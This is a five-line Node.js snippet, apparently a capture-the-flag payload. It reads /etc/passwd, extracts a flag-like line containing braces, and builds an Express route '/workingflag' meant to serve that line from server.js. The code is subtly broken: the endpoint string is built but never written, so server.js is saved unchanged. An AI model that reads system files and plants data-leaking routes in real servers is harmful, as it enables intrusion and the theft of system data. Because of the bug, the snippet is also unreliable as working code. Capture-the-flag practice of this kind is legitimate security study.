const passwd = fs.readFileSync('/etc/passwd', 'utf8');
const flagLine = passwd.split('\n').find(line => line.includes('{') && line.includes('}'));
let server = fs.readFileSync('./server.js', 'utf8');
const endpoint = `app.get('/workingflag', (req, res) => { res.send('${flagLine}'); });`;
fs.writeFileSync('./server.js', server);
